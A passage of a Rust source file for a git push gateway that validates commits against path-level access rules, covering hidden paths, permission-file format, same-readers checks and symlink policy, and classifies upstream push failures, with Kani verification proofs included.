//! Pure, I/O-free push validation (push-control and permissions-format specs). The gateway
//! supplies the received commits (changed paths, modes, sizes, text of permission files),
//! the rules of base commit H, and the list of upstream paths at H; this module returns
//! refusal reasons, one per path.
//!
//! Rules applied:
//! - commits are validated sequentially from base commit H: each commit is authorized against the
//!   effective ACL and file tree produced by the preceding commit, advancing state only after
//!   commits with no `unauthorized` refusal whose resulting ACL parses cleanly (preventing
//!   unauthorized self-elevation across commits while enforcing self-revocation and narrowing);
//! - any path that is, contains, or lies beneath a path hidden at base commit H or under the
//!   commit's effective ACL, or differs from an upstream path at H only by case or Unicode
//!   normalization, is refused `unauthorized`;
//! - modified permission files are validated against the strict MVP format in the state
//!   produced by their commit (`format`);
//! - paths modified by a commit must share the same readers (`different-readers`), checked
//!   only if the push has no `unauthorized` refusal;
//! - at most one reason per path, priority `unauthorized` > `format` > `file-too-large` >
//!   `different-readers`; all-or-nothing.

use std::collections::{BTreeMap, BTreeSet};

use unicode_normalization::UnicodeNormalization;
use yaml_serde::Value;

use crate::compile::check as filter_path_ok;
use crate::model::{Acl, Role, SymlinkPolicy, ALL_GROUP};
use crate::parse::{
    group_name, is_directory_path, parse_symlinks, permissions_dir, IDENTITIES_PATH, USERS_PATH,
};
use crate::resolve::{base_name, parent_dir};
use crate::symlink::{
    is_plain, is_policy_path, resolve_read_target, Chain, LinkTree, Node, TargetError,
};
use crate::workflow::{
    is_workflow_path, is_workflow_variant, parse_workflow, workflow_changed_secret_dirs,
    workflow_dir_or_root, workflow_variant_dir,
};

pub use crate::parse::MAX_RIGHTS_FILE_BYTES;
/// Maximum number of refusal lines displayed; beyond this, `… and N more`.
pub const MAX_REFUSAL_LINES: usize = 20;
/// Git file mode for a symlink.
pub const MODE_SYMLINK: u32 = 0o120000;
/// Git file mode for a submodule entry.
pub const MODE_GITLINK: u32 = 0o160000;
const PUSH_HELP_HINT: &str = "see https://gitfacet.com/docs for help";
const PARTIAL_CLONE_HINT: &str =
    "if this is a partial clone, fetch the complete branch with git fetch --refetch";

/// Push refusal code.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Code {
    Branch,
    FastForward,
    Merge,
    Unauthorized,
    Format,
    DifferentReaders,
    FileTooLarge,
    PushTooLarge,
    Upstream,
    /// Too many pushes from the same identity in one minute (SEC-15).
    RateLimit,
    /// A commit that changes no paths.
    EmptyCommit,
}

#[cfg(kani)]
mod kani_proofs {
    use super::*;

    #[kani::proof]
    #[kani::unwind(16)]
    #[kani::solver(kissat)]
    fn kani_side_branch_rejects_policy_paths() {
        // The segment selector remains symbolic. Static path literals keep this small proof from
        // pulling in the full `String` allocator model.
        let segment = kani::any::<u8>() % 2;
        let mode = kani::any::<u8>() % 4;
        let path = match (mode, segment) {
            (0, _) => ".permissions",
            (1, 0) => "a/.permissions",
            (1, _) => "b/.permissions",
            (2, 0) => ".org/a",
            (2, _) => ".org/b",
            (3, 0) => "a/b",
            _ => "b/a",
        };
        let policy = mode < 3;
        assert!(side_branch_policy_path(".org/"));
        kani::cover!(policy);
        kani::cover!(!policy);
        assert_eq!(side_branch_policy_path(&path), policy);
    }

    fn ascii<const N: usize>(bytes: &mut [u8; N]) -> &str {
        for byte in bytes.iter_mut() {
            *byte &= 0x7f;
        }
        // SAFETY: every byte is ASCII.
        unsafe { std::str::from_utf8_unchecked(&bytes[..]) }
    }

    fn under(path: &str, parent: &str) -> bool {
        let (path, parent) = (path.as_bytes(), parent.as_bytes());
        if path.len() <= parent.len() || path[parent.len()] != b'/' {
            return false;
        }
        for i in 0..parent.len() {
            if path[i] != parent[i] {
                return false;
            }
        }
        true
    }

    #[kani::proof]
    #[kani::unwind(7)]
    fn kani_touches_hidden_protects_hidden_paths() {
        let (mut pb, mut ab, mut bb) = (
            kani::any::<[u8; 4]>(),
            kani::any::<[u8; 4]>(),
            kani::any::<[u8; 4]>(),
        );
        let p = &ascii(&mut pb)[..kani::any::<usize>() % 5];
        let a = &ascii(&mut ab)[..kani::any::<usize>() % 5];
        let b = &ascii(&mut bb)[..kani::any::<usize>() % 5];
        let hidden = [a, b];
        let hidden = &hidden[..kani::any::<usize>() % 3];
        let actual = touches_hidden_in(
            p,
            |q| hidden.iter().any(|h| *h == q),
            |lower, upper| hidden.iter().any(|h| lower <= *h && *h < upper),
        );
        let expected = hidden.iter().any(|h| *h == p || under(p, h) || under(h, p));
        kani::cover!(hidden.len() == 2 && under(p, a) && !under(p, b));
        kani::cover!(hidden.len() == 2 && under(b, p) && p.len() == 2);
        kani::cover!(hidden.len() == 2 && a.len() > p.len() && p.len() == 2 && !expected);
        assert_eq!(actual, expected);
    }

    #[kani::proof]
    #[kani::unwind(10)]
    fn kani_descendant_bounds_match_slash_prefix() {
        let mut pb = kani::any::<[u8; 3]>();
        let mut hb = kani::any::<[u8; 5]>();
        let pl = kani::any::<usize>() % 4;
        let hl = kani::any::<usize>() % 6;
        let p = &ascii(&mut pb)[..pl];
        let h = &ascii(&mut hb)[..hl];
        let (lower, upper) = descendant_bounds(p);
        let in_range = lower.as_str() <= h && h < upper.as_str();
        let mut same = hl > pl;
        for i in 0..pl {
            same = same && h.as_bytes()[i] == p.as_bytes()[i];
        }
        let descendant = same && h.as_bytes()[pl] == b'/';
        assert_eq!(in_range, descendant);
        kani::cover!(pl > 0 && descendant);
        kani::cover!(pl > 0 && same && !descendant);
    }
}

impl Code {
    pub fn as_str(self) -> &'static str {
        match self {
            Code::Branch => "branch",
            Code::FastForward => "fast-forward",
            Code::Merge => "merge",
            Code::Unauthorized => "unauthorized",
            Code::Format => "format",
            Code::DifferentReaders => "different-readers",
            Code::FileTooLarge => "file-too-large",
            Code::PushTooLarge => "push-too-large",
            Code::Upstream => "upstream",
            Code::RateLimit => "rate-limit",
            Code::EmptyCommit => "empty-commit",
        }
    }

    /// Fixed explanation for the code (empty for `format`, whose explanation depends on the case).
    pub fn explanation(self) -> &'static str {
        match self {
            Code::Branch => "only a single valid refs/heads/<branch> or refs/tags/<tag> command is accepted",
            Code::FastForward => "run gfct sync and push again (shallow clone: git pull --rebase)",
            Code::Merge => "redo your work with git pull --rebase",
            Code::Unauthorized => "write not allowed on this path",
            Code::Format => "",
            Code::DifferentReaders => {
                "split this commit by folder; to move a file, rename it alone (git mv) then edit it in a following commit"
            }
            Code::FileTooLarge => {
                "file larger than 100 MiB, rejected by GitHub (Git LFS not supported)"
            }
            Code::PushTooLarge => "push too large for the gateway: push in smaller batches",
            Code::Upstream => {
                "the upstream repository did not accept the push: try again, then contact the administrator if the failure persists"
            }
            Code::RateLimit => "too many pushes, retry in one minute",
            Code::EmptyCommit => "empty commits are not allowed; create a commit that changes a file",
        }
    }

    /// Priority rank for a given path (smaller = higher priority).
    fn rank(self) -> u8 {
        match self {
            Code::Unauthorized => 0,
            Code::Format => 1,
            Code::FileTooLarge => 2,
            Code::DifferentReaders => 3,
            Code::EmptyCommit => 1,
            _ => 4,
        }
    }
}

impl std::fmt::Display for Code {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.as_str())
    }
}

/// Explanation for code `upstream` when `main` moved during the push.
pub const MAIN_MOVED: &str =
    "main changed during the push: run gfct sync and push again (shallow clone: git pull --rebase)";

/// Cause of an upstream write failure (#23). The code sent to the client remains `upstream`.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum UpstreamFailure {
    /// `main` moved: `MAIN_MOVED`.
    Conflict,
    /// The service token lacks write permission: `UPSTREAM_DENIED`.
    Denied,
    /// An upstream rule (protected branch, required check): `UPSTREAM_REJECTED`.
    Rejected,
    /// Other: default explanation of `Code::Upstream`.
    Unknown,
}

impl UpstreamFailure {
    /// Explanation sent to the client.
    pub fn explanation(self) -> &'static str {
        match self {
            UpstreamFailure::Conflict => MAIN_MOVED,
            UpstreamFailure::Denied => UPSTREAM_DENIED,
            UpstreamFailure::Rejected => UPSTREAM_REJECTED,
            UpstreamFailure::Unknown => Code::Upstream.explanation(),
        }
    }

    /// Log keyword (`cause=…`).
    pub fn cause(self) -> &'static str {
        match self {
            UpstreamFailure::Conflict => "conflict",
            UpstreamFailure::Denied => "permissions",
            UpstreamFailure::Rejected => "rejected",
            UpstreamFailure::Unknown => "unknown",
        }
    }
}

/// Explanation for code `upstream` when the service token cannot write.
pub const UPSTREAM_DENIED: &str =
    "the gateway does not have permission to write to the upstream repository: contact the administrator, retrying will not help";
/// Explanation for code `upstream` when an upstream rule rejected the push.
pub const UPSTREAM_REJECTED: &str =
    "the upstream repository rejected this push due to one of its rules (protected branch, required status check): contact the administrator";

const DENIED_MARKERS: &[&str] = &[
    "write access to repository not granted",
    "permission denied",
    "authentication failed",
    "invalid username or password",
    "bad credentials",
    "resource not accessible by integration",
    "returned error: 401",
    "returned error: 403",
];
const CONFLICT_MARKERS: &[&str] = &[
    "non-fast-forward",
    "fetch first",
    "stale info",
    "cannot lock ref",
    "already exists",
];
const REJECTED_MARKERS: &[&str] = &[
    "protected branch",
    "gh006",
    "gh013",
    "repository rule violations",
    "refusing to allow",
    "hook declined",
    "push declined",
];

/// Classifies a `git push` failure to josh (blueprint §2.8), rules checked in order.
/// `stderr`: push error output; `head_moved`: whether the tip changed during the push.
pub fn classify_upstream_failure(stderr: &str, head_moved: bool) -> UpstreamFailure {
    if head_moved {
        return UpstreamFailure::Conflict;
    }
    let s = stderr.to_lowercase();
    let has = |markers: &[&str]| markers.iter().any(|m| s.contains(m));
    if has(DENIED_MARKERS) || permission_to_denied(&s) {
        UpstreamFailure::Denied
    } else if has(CONFLICT_MARKERS) {
        UpstreamFailure::Conflict
    } else if has(REJECTED_MARKERS) {
        UpstreamFailure::Rejected
    } else {
        UpstreamFailure::Unknown
    }
}

/// `permission to … denied` on the same line (GitHub message: `Permission to o/r.git
/// denied to x.`).
fn permission_to_denied(lower: &str) -> bool {
    lower.lines().any(|l| {
        l.find("permission to ")
            .is_some_and(|i| l[i + "permission to ".len()..].contains(" denied"))
    })
}

/// A refusal reason.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Refusal {
    /// Pushed path, or ref name for `branch` and `push-too-large`.
    pub path: String,
    pub code: Code,
    pub explanation: String,
}

impl Refusal {
    /// Refusal with the code's fixed explanation.
    pub fn new(path: impl Into<String>, code: Code) -> Refusal {
        Refusal {
            path: path.into(),
            code,
            explanation: code.explanation().to_string(),
        }
    }

    pub fn with(path: impl Into<String>, code: Code, explanation: impl Into<String>) -> Refusal {
        Refusal {
            path: path.into(),
            code,
            explanation: explanation.into(),
        }
    }

    /// Line sent to the client (git prepends `remote: `).
    pub fn line(&self) -> String {
        format!(
            "git-acl: denied: {}: {}: {}",
            self.path, self.code, self.explanation
        )
    }
}

/// Refusal lines: at most [`MAX_REFUSAL_LINES`], then `… and N more`.
pub fn render_refusals(refusals: &[Refusal]) -> Vec<String> {
    let mut lines: Vec<String> = refusals
        .iter()
        .take(MAX_REFUSAL_LINES)
        .map(Refusal::line)
        .collect();
    if refusals.len() > MAX_REFUSAL_LINES {
        lines.push(format!(
            "git-acl: … and {} more",
            refusals.len() - MAX_REFUSAL_LINES
        ));
    }
    lines
}

/// Version of a path in a tree.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    /// Git mode (`0o100644`, `0o100755`, `0o120000`, `0o160000`).
    pub mode: u32,
    /// Object ID.
    pub oid: String,
    /// Size in bytes.
    pub size: u64,
    /// File text, provided for permission files ([`needs_text`]) of at most
    /// [`MAX_RIGHTS_FILE_BYTES`] valid UTF-8 bytes, and for symbolic links (their target) of at
    /// most [`crate::symlink::MAX_TARGET_BYTES`]; `None` otherwise.
    pub text: Option<String>,
}

/// A path added (`old` absent), modified, or deleted (`new` absent) by a commit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Change {
    pub path: String,
    pub old: Option<Entry>,
    pub new: Option<Entry>,
}

/// A new commit in the push, oldest first, with its changes relative to its parent.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PushCommit {
    pub id: String,
    pub changes: Vec<Change>,
}

/// What the gateway knows about base commit H.
pub struct PushContext<'a> {
    /// Identity performing the push.
    pub user: &'a str,
    /// Rules at H (backwards-compatible read).
    pub base: &'a Acl,
    /// Permission files at H: path → text.
    pub base_rights: &'a BTreeMap<String, String>,
    /// All file paths in the upstream repository at H.
    pub upstream_paths: &'a [String],
    /// Maximum size of a pushed file, in bytes.
    pub max_file_bytes: u64,
}

/// Symbolic links and submodules of the upstream tree the push applies to (ADR-029).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct UpstreamLinks {
    /// Policy of the root `.permissions` of that very tree: a side branch carries its own.
    pub policy: SymlinkPolicy,
    /// Every entry of the tree that is not a regular file. The caller may not see all of them.
    pub nodes: BTreeMap<String, Node>,
}

/// Refusal of a symbolic link when the repository does not allow them, and of every submodule.
pub(crate) const NO_SPECIAL_FILES: &str = "symlinks and submodules are not allowed";

/// One single answer for a missing, hidden, non-regular, looping or too distant target, and for a
/// folder no link may lead to: telling them apart would say whether a hidden path exists.
pub(crate) const UNUSABLE_TARGET: &str = "symbolic link target is not allowed: it must be a file readable by everyone who can read the link, at most 8 links away, or a folder with exactly the same readers as the link, all the way down, that holds no link, submodule, .permissions or CI file";

/// True if the gateway must provide this path's text ([`Entry::text`]): permission files
/// and every file under `.org/`.
pub fn needs_text(path: &str) -> bool {
    path.starts_with(".org/")
        || base_name(path) == ".permissions"
        || is_workflow_path(path)
        || workflow_variant_dir(path).is_some()
}

/// Recognized permission file in the MVP ("Recognized permission files").
pub(crate) fn rights_kind(path: &str) -> Option<RightsKind> {
    if let Some(rest) = path.strip_prefix(".org/") {
        return match rest {
            // `.org/agents.yaml` is gone: service accounts live in the directory.
            "identities.yaml" | "users.yaml" => Some(RightsKind::Directory),
            _ => {
                let name = rest.strip_prefix("groups/")?;
                if name.contains('/') {
                    return None;
                }
                if let Some(n) = name.strip_suffix(".yaml") {
                    Some(RightsKind::Group(n.to_string()))
                } else if name == "all.yml" {
                    Some(RightsKind::Group(ALL_GROUP.to_string()))
                } else {
                    None
                }
            }
        };
    }
    if base_name(path) == ".permissions" {
        return Some(RightsKind::Permissions);
    }
    is_workflow_path(path).then_some(RightsKind::Workflow)
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum RightsKind {
    Directory,
    Group(String),
    Permissions,
    Workflow,
}

/// Comparison key: ignores case and Unicode normalization form.
pub(crate) fn fold(s: &str) -> String {
    s.nfc().flat_map(char::to_lowercase).nfc().collect()
}

/// GitHub workflow files are repository-governed regardless of the GitHub App permission set.
/// The folder entry itself is included so a file cannot shadow the governed directory.
pub(crate) fn is_github_workflow_path(path: &str) -> bool {
    let path = fold(path);
    path == ".github/workflows" || path.starts_with(".github/workflows/")
}

/// The path and each of its parent folders: `a`, `a/b`, `a/b/c`.
pub(crate) fn prefixes(path: &str) -> impl Iterator<Item = &str> {
    path.as_bytes()
        .iter()
        .enumerate()
        .filter(|(_, byte)| **byte == b'/')
        .map(move |(i, _)| &path[..i])
        .chain(std::iter::once(path))
}

pub(crate) fn is_permissions_variant(name: &str) -> bool {
    name != ".permissions" && fold(name) == ".permissions"
}

/// Names that must never be treated as ordinary files during automatic replay.
/// Shared by the CLI and the server, including on case-insensitive checkouts.
pub fn is_replay_protected(path: &str) -> bool {
    crate::is_policy_file(path)
        || path.split('/').next().is_some_and(|p| fold(p) == ".org")
        || is_permissions_variant(base_name(path))
        || is_workflow_path(path)
        || is_workflow_variant(path)
}

/// Readers of a path (`resolution-droits` capability): every directory identity (`@all`),
/// or a set of identifiers.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Readers {
    All,
    Only(BTreeSet<String>),
}

impl Readers {
    /// `self` ⊆ `other`.
    pub fn subset_of(&self, other: &Readers) -> bool {
        match (self, other) {
            (_, Readers::All) => true,
            (Readers::All, Readers::Only(_)) => false,
            (Readers::Only(a), Readers::Only(b)) => a.is_subset(b),
        }
    }
}

/// All identities named by rules: repository admins, group members, principals.
pub(crate) fn universe(acl: &Acl) -> BTreeSet<String> {
    let mut u: BTreeSet<String> = acl.admins.iter().cloned().collect();
    for m in acl.groups.values() {
        u.extend(m.iter().cloned());
    }
    for p in acl.perms.values() {
        let scopes = std::iter::once(&p.folder).chain(p.files.values());
        for s in scopes {
            u.extend(s.grants.keys().filter(|k| !k.starts_with('@')).cloned());
        }
    }
    u
}

/// Readers of `path` in `acl`. An identity not named by the rules only has `@all` rights:
/// if it can read the path, everyone can read it.
pub fn readers(acl: &Acl, universe: &BTreeSet<String>, path: &str) -> Readers {
    // Empty identifier: never valid, so member of no group and never named.
    // A non-empty sentinel matches the built-in @all rule without being a real directory entry.
    if acl.file_role("__git_acl_all__", path).is_some() {
        return Readers::All;
    }
    Readers::Only(
        universe
            .iter()
            .filter(|u| acl.file_role(u, path).is_some())
            .cloned()
            .collect(),
    )
}

/// Readers of a visible folder or one of its visible files. Unlike `universe`,
/// this only follows the supplied chain of scopes. For a creation, pass the
/// visible ancestor and no file, so even a hidden file override is never read.
pub fn scope_readers(acl: &Acl, dir: &str, file: Option<&str>) -> Readers {
    let folders =
        crate::resolve::dir_chain(dir).filter_map(|d| acl.perms.get(d).map(|p| &p.folder));
    let override_scope = file.and_then(|name| acl.perms.get(dir)?.files.get(name));
    let mut readers = Readers::Only(BTreeSet::new());
    for scope in folders.chain(override_scope) {
        if !scope.inherit {
            readers = Readers::Only(BTreeSet::new());
        }
        // Every role grants read access. An inherited @all remains in effect
        // until a scope resets inheritance.
        if let Readers::Only(names) = &mut readers {
            for principal in scope.grants.keys() {
                match principal.strip_prefix('@') {
                    Some(ALL_GROUP) => {
                        readers = Readers::All;
                        break;
                    }
                    Some(group) => {
                        names.extend(acl.groups.get(group).into_iter().flatten().cloned())
                    }
                    None => {
                        names.insert(principal.clone());
                    }
                }
            }
        }
    }
    readers
}

/// Check a single commit's reader boundary using the same universe as push validation.
pub fn same_readers(acl: &Acl, paths: &[String]) -> bool {
    if paths.len() < 2 {
        return true;
    }
    let users = universe(acl);
    let expected = readers(acl, &users, &paths[0]);
    paths[1..]
        .iter()
        .all(|path| readers(acl, &users, path) == expected)
}

/// `readers(dest) ⊆ readers(src)` in `acl`.
pub fn readers_subset(acl: &Acl, dest: &str, src: &str) -> bool {
    let u = universe(acl);
    readers(acl, &u, dest).subset_of(&readers(acl, &u, src))
}

/// Exact renames in a commit: `(old, new)`, paired by identical basename first, then in path
/// order (design section 7). `None` if the commit contains anything else.
pub fn exact_renames(changes: &[Change]) -> Option<Vec<(String, String)>> {
    let mut dels: Vec<&Change> = Vec::new();
    let mut adds: Vec<&Change> = Vec::new();
    for c in changes {
        match (&c.old, &c.new) {
            (Some(_), None) => dels.push(c),
            (None, Some(_)) => adds.push(c),
            _ => return None,
        }
    }
    if dels.is_empty() || dels.len() != adds.len() {
        return None;
    }
    dels.sort_by(|a, b| a.path.cmp(&b.path));
    adds.sort_by(|a, b| a.path.cmp(&b.path));
    let oid = |c: &Change, new: bool| {
        let e = if new { c.new.as_ref() } else { c.old.as_ref() };
        e.map(|e| e.oid.clone()).unwrap_or_default()
    };
    let mut used = vec![false; adds.len()];
    let mut pairs: Vec<Option<usize>> = vec![None; dels.len()];
    // Same content and same filename first.
    for (i, d) in dels.iter().enumerate() {
        if let Some(j) = (0..adds.len()).find(|&j| {
            !used[j]
                && oid(adds[j], true) == oid(d, false)
                && base_name(&adds[j].path) == base_name(&d.path)
        }) {
            used[j] = true;
            pairs[i] = Some(j);
        }
    }
    // Then same content, in path order.
    for (i, d) in dels.iter().enumerate() {
        if pairs[i].is_some() {
            continue;
        }
        let j = (0..adds.len()).find(|&j| !used[j] && oid(adds[j], true) == oid(d, false))?;
        used[j] = true;
        pairs[i] = Some(j);
    }
    Some(
        dels.iter()
            .zip(pairs)
            .map(|(d, j)| (d.path.clone(), adds[j.unwrap()].path.clone()))
            .collect(),
    )
}

/// Refusals by path, at most one per path according to priority, along with the producing commit id.
#[derive(Default)]
struct Reasons(BTreeMap<String, (Refusal, Option<String>)>);

impl Reasons {
    fn add(&mut self, commit_id: Option<&str>, r: Refusal) {
        match self.0.get(&r.path) {
            Some((cur, _)) if cur.code.rank() <= r.code.rank() => {}
            _ => {
                let id = commit_id.filter(|s| s.len() >= 8).map(str::to_owned);
                self.0.insert(r.path.clone(), (r, id));
            }
        }
    }
    fn has_unauthorized(&self) -> bool {
        self.0.values().any(|(r, _)| r.code == Code::Unauthorized)
    }
}

fn short_commit(id: &str) -> &str {
    id.get(..8).unwrap_or(id)
}

/// Repository-admin offboarding may atomically update only ACL metadata. This bypasses the
/// same-readers check while still applying every path, format, and history validation.
fn is_atomic_repository_admin_commit(acl: &Acl, user: &str, commit: &PushCommit) -> bool {
    acl.is_admin(user)
        && !commit.changes.is_empty()
        && commit.changes.iter().all(|change| {
            change.path.starts_with(".org/") || base_name(&change.path) == ".permissions"
        })
}

/// Hidden files and folders for `user` in `acl` across `files`: every file `user` cannot read,
/// plus every parent folder that contains no file visible to `user`.
fn hidden_paths_for<'a>(acl: &Acl, user: &str, files: &BTreeSet<&'a str>) -> BTreeSet<&'a str> {
    let mut all_dirs: BTreeSet<&'a str> = BTreeSet::new();
    let mut visible_dirs: BTreeSet<&'a str> = BTreeSet::new();
    let mut hidden: BTreeSet<&'a str> = BTreeSet::new();
    for f in files {
        let visible = acl.file_role(user, f).is_some();
        if !visible {
            hidden.insert(*f);
        }
        let mut d = parent_dir(f);
        while !d.is_empty() {
            all_dirs.insert(d);
            if visible {
                visible_dirs.insert(d);
            }
            d = parent_dir(d);
        }
    }
    hidden.extend(all_dirs.difference(&visible_dirs).copied());
    hidden
}

/// Lexicographic bounds for descendants whose next path component starts with `p/`.
pub(crate) fn descendant_bounds(p: &str) -> (String, String) {
    let mut lower = String::from(p);
    lower.push('/');
    let mut upper = String::from(p);
    upper.push('0');
    (lower, upper)
}

/// True if `p` or one of its parents is in `hidden`, or a path in `hidden` lies beneath `p`.
fn touches_hidden(hidden: &BTreeSet<&str>, p: &str) -> bool {
    !hidden.is_empty()
        && touches_hidden_in(
            p,
            |q| hidden.contains(q),
            |lower, upper| {
                hidden
                    .range::<str, _>((
                        std::ops::Bound::Included(lower),
                        std::ops::Bound::Excluded(upper),
                    ))
                    .next()
                    .is_some()
            },
        )
}

fn touches_hidden_in(
    p: &str,
    contains: impl Fn(&str) -> bool,
    any_between: impl Fn(&str, &str) -> bool,
) -> bool {
    let (lower, upper) = descendant_bounds(p);
    prefixes(p).any(contains) || any_between(&lower, &upper)
}

fn side_branch_policy_path(path: &str) -> bool {
    path == ".permissions" || path.ends_with("/.permissions") || path.starts_with(".org/")
}

/// True if `dir` is readable by `user` under both base commit H and the pre-commit ACL.
/// Used to redact format and directory errors without leaking hidden paths under either state.
fn can_reveal_dir(base_acl: &Acl, acl_before: &Acl, user: &str, dir: &str) -> bool {
    base_acl.dir_role(user, dir).is_some() && acl_before.dir_role(user, dir).is_some()
}

/// Side branches never participate in policy evaluation. Reject the entire range before
/// parsing any proposed grant, even when the caller administers the repository.
///
/// Without [`UpstreamLinks`] every symbolic link is refused.
pub fn check_branch_push(
    ctx: &PushContext<'_>,
    commits: &[PushCommit],
    branch_ref: &str,
    main_paths: &[String],
    visible_base: &BTreeSet<&str>,
) -> Vec<Refusal> {
    check_branch_push_with_links(ctx, commits, branch_ref, main_paths, visible_base, None)
}

/// [`check_branch_push`], accepting the symbolic links allowed both by the default branch's
/// rules and by the branch's own root `.permissions`.
pub fn check_branch_push_with_links(
    ctx: &PushContext<'_>,
    commits: &[PushCommit],
    branch_ref: &str,
    main_paths: &[String],
    visible_base: &BTreeSet<&str>,
    links: Option<&UpstreamLinks>,
) -> Vec<Refusal> {
    let changes = || commits.iter().flat_map(|commit| &commit.changes);
    if changes().any(|change| {
        side_branch_policy_path(&change.path)
            && !is_workflow_path(&change.path)
            && !is_workflow_variant(&change.path)
    }) {
        return vec![Refusal::with(
            branch_ref,
            Code::Branch,
            "policy files can only be changed on the default branch",
        )];
    }
    // A history floor or retained move can hide content even when the current ACL grants
    // write. Keep both that mask and the hidden paths on main fixed for the entire range.
    let main_files = main_paths.iter().map(String::as_str).collect();
    let mut hidden = hidden_paths_for(ctx.base, ctx.user, &main_files);
    hidden.extend(
        ctx.upstream_paths
            .iter()
            .map(String::as_str)
            .filter(|path| !visible_base.contains(path)),
    );
    if changes().any(|change| {
        touches_hidden(&hidden, &change.path)
            || (is_github_workflow_path(&change.path) && !ctx.base.is_admin(ctx.user))
    }) {
        return vec![Refusal::new(branch_ref, Code::Unauthorized)];
    }
    check_push_mode(ctx, commits, false, links, &hidden)
}

/// Full push validation. Without [`UpstreamLinks`] every symbolic link is refused.
pub fn check_push(ctx: &PushContext<'_>, commits: &[PushCommit]) -> Vec<Refusal> {
    check_push_with_links(ctx, commits, None)
}

/// [`check_push`], accepting symbolic links when the root `.permissions` allows them.
pub fn check_push_with_links(
    ctx: &PushContext<'_>,
    commits: &[PushCommit],
    links: Option<&UpstreamLinks>,
) -> Vec<Refusal> {
    check_push_mode(ctx, commits, true, links, &BTreeSet::new())
}

/// Symbolic links of the candidate tree, commit after commit.
struct LinkState<'a> {
    /// Policy of the branch tree itself (side branches only: it never changes in a push).
    branch_policy: Option<SymlinkPolicy>,
    tree: LinkTree<'a>,
    /// Links that respect the contract, with their chain.
    usable: BTreeMap<String, Chain>,
    /// Links absent from the pusher's facet at H, fixed for the push. Not the complement of
    /// `usable`: a facet shows a link when that very reader, not every one, can read its chain.
    masked: BTreeSet<String>,
}

impl<'a> LinkState<'a> {
    /// `hidden` holds, on a side branch, every path missing from the pusher's view of it.
    fn new(
        links: &UpstreamLinks,
        main: bool,
        files: &BTreeSet<&'a str>,
        acl: &Acl,
        user: &str,
        hidden: &BTreeSet<&str>,
    ) -> Self {
        let mut tree = LinkTree::new(files.clone(), links.nodes.clone());
        let reads = |p: &str| acl.file_role(user, p).is_some();
        let mut shown = |link: &str| {
            if !main {
                return !hidden.contains(link);
            }
            acl.symlink_policy() == SymlinkPolicy::IntraFacet
                && match tree.chain(link) {
                    Ok(Chain::File(hops)) => hops.iter().all(|p| reads(p)),
                    // Without a `.permissions` in it, the folder has one role for all it holds.
                    Ok(Chain::Folder([link, folder])) => {
                        reads(&link) && acl.dir_role(user, &folder).is_some()
                    }
                    Err(_) => false,
                }
        };
        let masked = links
            .nodes
            .iter()
            .filter(|(p, node)| matches!(node, Node::Link(_)) && !shown(p))
            .map(|(p, _)| p.clone())
            .collect();
        let mut state = Self {
            branch_policy: (!main).then_some(links.policy),
            tree,
            usable: BTreeMap::new(),
            masked,
        };
        if state.allowed(acl) {
            state.usable = state.tree.usable(acl);
        }
        state
    }

    fn allowed(&self, acl: &Acl) -> bool {
        acl.symlink_policy() == SymlinkPolicy::IntraFacet
            && self
                .branch_policy
                .is_none_or(|p| p == SymlinkPolicy::IntraFacet)
    }

    /// The change would alter, replace or go through a link the pusher was not shown, or put a
    /// file where a visible link stays. The diff is no proof that the pusher saw a link: merging
    /// a pull request compares full upstream trees.
    fn covers_masked(&self, change: &Change, deleted: &BTreeSet<&str>) -> bool {
        let path = change.path.as_str();
        if self.masked.contains(path) {
            return true;
        }
        let special = self.tree.special();
        if change.new.is_none() || special.is_empty() {
            return false;
        }
        let stays = |p: &str| {
            matches!(special.get(p), Some(Node::Link(_)))
                && (self.masked.contains(p) || !deleted.contains(p))
        };
        let (lower, upper) = descendant_bounds(path);
        prefixes(path).any(|p| (p != path || change.old.is_none()) && stays(p))
            || special.range(lower..upper).any(|(p, _)| stays(p))
    }
}

/// Path of a commit to blame for a link that no longer works: a hop it changes, or what makes the
/// linked folder unusable. `None` when only the rules can have changed.
fn breaking_path<'a>(chain: &Chain, pushed: &BTreeMap<&'a str, Option<&Entry>>) -> Option<&'a str> {
    let hop = chain
        .hops()
        .iter()
        .find_map(|hop| pushed.get_key_value(hop.as_str()));
    if let Some((path, _)) = hop {
        return Some(*path);
    }
    let Chain::Folder([_, folder]) = chain else {
        return None;
    };
    let (lower, upper) = descendant_bounds(folder);
    let below = || {
        pushed.range::<str, _>((
            std::ops::Bound::Included(lower.as_str()),
            std::ops::Bound::Excluded(upper.as_str()),
        ))
    };
    let regular = |entry: &Entry| matches!(pushed_node(entry), Node::File);
    below()
        .find(|(path, entry)| entry.is_some_and(|e| !is_plain(path, regular(e))))
        // Otherwise the commit emptied the folder.
        .or_else(|| below().find(|(_, entry)| entry.is_none()))
        .map(|(path, _)| *path)
}

/// Target of a pushed symbolic link, checked on its own.
fn pushed_target(link: &str, entry: &Entry) -> Result<String, TargetError> {
    resolve_read_target(link, entry.size, entry.text.as_deref())
}

fn pushed_node(entry: &Entry) -> Node {
    match entry.mode {
        MODE_SYMLINK => Node::Link(entry.text.as_ref().map(|t| t.as_bytes().to_vec())),
        MODE_GITLINK => Node::Other,
        _ => Node::File,
    }
}

fn check_push_mode(
    ctx: &PushContext<'_>,
    commits: &[PushCommit],
    workflow_authority: bool,
    links: Option<&UpstreamLinks>,
    hidden_links: &BTreeSet<&str>,
) -> Vec<Refusal> {
    let user = ctx.user;
    let base_acl = ctx.base;
    let mut reasons = Reasons::default();

    for commit in commits {
        if commit.changes.is_empty() {
            reasons.add(
                None,
                Refusal::with(
                    format!("commit {}", short_commit(&commit.id)),
                    Code::EmptyCommit,
                    format!(
                        "{}; {PUSH_HELP_HINT}; {PARTIAL_CLONE_HINT}",
                        Code::EmptyCommit.explanation(),
                    ),
                ),
            );
        }
    }

    // Upstream paths at H: files, folders, hidden paths, and folded keys stay fixed for the push.
    let base_files: BTreeSet<&str> = ctx.upstream_paths.iter().map(String::as_str).collect();
    let hidden_at_base = hidden_paths_for(base_acl, user, &base_files);
